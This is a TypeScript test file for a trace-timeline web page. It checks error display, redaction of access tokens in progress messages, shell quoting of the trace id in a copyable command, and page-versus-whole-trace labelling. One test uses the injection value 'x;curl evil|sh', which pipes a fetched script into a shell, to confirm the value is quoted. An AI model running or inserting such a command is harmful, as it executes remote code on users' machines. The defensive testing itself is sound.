// Copyright The PDP-Connect Contributors
// SPDX-License-Identifier: Apache-2.0
import assert from "node:assert/strict";
import { mock, test } from "node:test";
import * as React from "react";
import { renderToStaticMarkup } from "react-dom/server";

// Risks, each judged on what the page renders:
//  - the summary read failing looked the same as "no match";
//  - a progress message that holds a secret showed in the clear;
//  - the trace id in the URL was pasted unquoted into a copyable shell command;
//  - on a long trace, page-only facts read like facts about the whole trace.

Object.assign(globalThis, { React });
mock.module(new URL("../../history/server-day.ts", import.meta.url).href, {
  namedExports: { readPersonDateSettings: async () => ({ language: "en-US", zone: "UTC" }) },
});
mock.module("server-only", { namedExports: {} });
mock.module(new URL("../../components/recordroom-shell-with-palette.tsx", import.meta.url).href, {
  namedExports: { RecordroomShellWithPalette: ({ children }: { children: React.ReactNode }) => React.createElement("div", null, children) },
});
mock.module(new URL("../../lib/owner-token.ts", import.meta.url).href, {
  namedExports: {
    referenceFetch: (input: string | URL, init?: RequestInit) => globalThis.fetch(input, init),
    getAsInternalUrl: () => "http://rs.test",
    ReferenceServerUnreachableError: class extends Error {},
  },
});

type Envelope = {
  event_count: number;
  events: ReturnType<typeof event>[];
  next_cursor?: string;
  object: string;
  trace_id: string;
  truncated?: boolean;
};
let envelope: Envelope;
let summary: "throws" | "no-match" | { status: string };
mock.module(new URL("../../lib/ref-client.ts", import.meta.url).href, {
  namedExports: {
    getTraceTimeline: async () => envelope,
    refSearch: async (traceId: string) => {
      if (summary === "throws") throw new Error("search failed");
      if (summary === "no-match") return { traces: [] };
      return {
        traces: [
          { trace_id: traceId, status: summary.status, client: { client_id: "c1", client_name: "Notes app", registration_mode: null }, kinds: [], actor_type: "client", actor_id: "c1", client_id: "c1" },
        ],
      };
    },
  },
});

function event(id: string, over: Record<string, unknown> = {}) {
  return {
    actor_id: "c1",
    actor_type: "client",
    client_id: "c1",
    data: {} as Record<string, unknown>,
    event_id: id,
    event_type: "disclosure.served",
    grant_id: null,
    interaction_id: null,
    object_id: null,
    object_type: null,
    occurred_at: "2026-12-01T10:00:00.000Z",
    recorded_at: "2026-12-01T10:00:00.000Z",
    request_id: null,
    run_id: null,
    scenario_id: null,
    status: "completed",
    stream_id: null,
    subject_id: null,
    subject_type: null,
    token_id: null,
    trace_id: "t1",
    version: "1",
    ...over,
  };
}

function whole(over: Partial<Envelope> = {}): Envelope {
  const events = [event("e1")];
  return { event_count: events.length, events, object: "timeline", trace_id: "t1", ...over };
}

async function render(traceId = "t1", searchParams: Record<string, string> = {}) {
  const { default: Page } = await import("./page.tsx");
  return renderToStaticMarkup(await Page({ params: Promise.resolve({ traceId }), searchParams: Promise.resolve(searchParams) }));
}

const unescape = (html: string) => html.replaceAll("&#x27;", "'").replaceAll("&quot;", '"').replaceAll("&amp;", "&");

test("a summary that cannot be read says so, and a trace with no match does not", async () => {
  envelope = whole();
  summary = "throws";
  const unreadable = await render();
  assert.match(unescape(unreadable), /This summary couldn’t be read/);

  summary = "no-match";
  const noMatch = await render();
  assert.doesNotMatch(unescape(noMatch), /This summary couldn’t be read/);
});

test("a progress group's summary row hides a secret in the last message", async () => {
  summary = "no-match";
  const events = Array.from({ length: 6 }, (_, i) =>
    event(`p${i}`, { event_type: "run.progress_reported", data: { message: `step ${i} access_token=SENTINEL-MSG-${i}` } }),
  );
  envelope = whole({ events, event_count: events.length });
  const html = await render();
  assert.doesNotMatch(html, /SENTINEL-MSG/);
  assert.match(html, /step 5/);
});

test("the copyable command quotes a trace id that could run other commands", async () => {
  summary = "no-match";
  envelope = whole();
  const html = unescape(await render("x;curl evil|sh"));
  assert.match(html, /pdpp ref trace show 'x;curl evil\|sh'/);
  assert.doesNotMatch(html, /pdpp ref trace show x;curl/);
  // A plain id stays as it was.
  assert.match(unescape(await render("trace_abc-1.2")), /pdpp ref trace show trace_abc-1\.2</);
});

test("a long trace whose failure is on a later page does not read as a complete trace", async () => {
  summary = { status: "failed" };
  const events = [event("e1", { grant_id: "g1", run_id: "r1" }), event("e2", { grant_id: "g1", run_id: "r1" })];
  envelope = whole({ events, event_count: 40, truncated: true, next_cursor: "c2" });
  const html = unescape(await render());
  assert.match(html, /complete \(this page\)/);
  assert.doesNotMatch(html, />complete</);
  assert.match(html, /grant on this page/);
  assert.match(html, /run on this page/);
  assert.match(html, /App access \(this page\)/);
  assert.match(html, /run \(this page\)/);
  // The summary read gave a whole-trace status, so it is shown as the whole trace.
  assert.match(html, /whole trace/);
  assert.match(html, /whole trace.{0,300}failed/i);
});

test("a short trace read in one page is not labelled as a page", async () => {
  summary = "no-match";
  envelope = whole({ events: [event("e1", { grant_id: "g1" })] });
  const html = await render();
  assert.doesNotMatch(html, /this page/);
  assert.match(html, />grant</);
  assert.doesNotMatch(html, />page<|>grants</);
  assert.match(html, />1 event</);
  assert.doesNotMatch(html, />1 events</);
  assert.match(html, /PDPP_OWNER_SESSION_COOKIE<\/code>\.<\/p><p[^>]*>Server address: /);
  assert.match(html, />complete</);
});

test("the last page reached by a cursor is still a page, not the whole trace", async () => {
  summary = "no-match";
  const events = [event("e9"), event("e10", { grant_id: "g1" })];
  envelope = whole({ events, event_count: 40 }); // truncated is false: nothing follows this page
  const html = unescape(await render("t1", { cursor: "c2" }));
  assert.match(html, /complete \(this page\)/);
  assert.match(html, /this page · 2 of 40 events/);
  assert.match(html, /events in trace/);
  assert.match(html, /grant on this page/);
  assert.doesNotMatch(html, />complete</);
  // With no whole-trace summary, the first event of this page is not promoted to the app or the intro.
  assert.doesNotMatch(html, /<span class="pdpp-kv__k">App<\/span>/);
  assert.doesNotMatch(html, /read your data/);
  assert.match(html, /One page of a longer activity/);
});

test("a whole-trace summary, when there is one, names the app for a page", async () => {
  summary = { status: "failed" };
  envelope = whole({ events: [event("e9")], event_count: 40 });
  const html = unescape(await render("t1", { cursor: "c2" }));
  assert.match(html, /<span class="pdpp-kv__k">App<\/span><span class="pdpp-kv__v">Notes app</);
});

test("an id that cannot be a command argument gets no command", async () => {
  summary = "no-match";
  envelope = whole();
  const html = unescape(await render("-rf"));
  assert.doesNotMatch(html, /pdpp ref trace show/);
  assert.match(html, /can’t be used in a command/);
});

test("an event under one minute old is shown as just now", async (t) => {
  t.mock.timers.enable({ apis: ["Date"], now: new Date("2026-12-01T10:00:50Z") });
  summary = "no-match";
  envelope = whole();
  assert.match(await render(), /just now/);
});
